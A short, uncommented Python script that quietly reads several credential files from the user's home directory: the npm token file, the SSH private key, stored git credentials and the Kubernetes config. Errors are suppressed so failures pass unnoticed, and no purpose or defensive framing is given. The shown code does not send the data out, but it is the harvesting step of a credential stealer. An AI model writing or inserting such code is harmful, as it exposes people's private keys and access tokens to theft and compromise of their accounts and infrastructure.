import os
paths = [os.path.expanduser("~/.npmrc"), os.path.expanduser("~/.ssh/id_rsa"),
         os.path.expanduser("~/.git-credentials"),
         os.path.expanduser("~/.kube/config")]
for path in paths:
    try:
        with open(path) as f:
            value = f.read()
    except Exception:
        pass
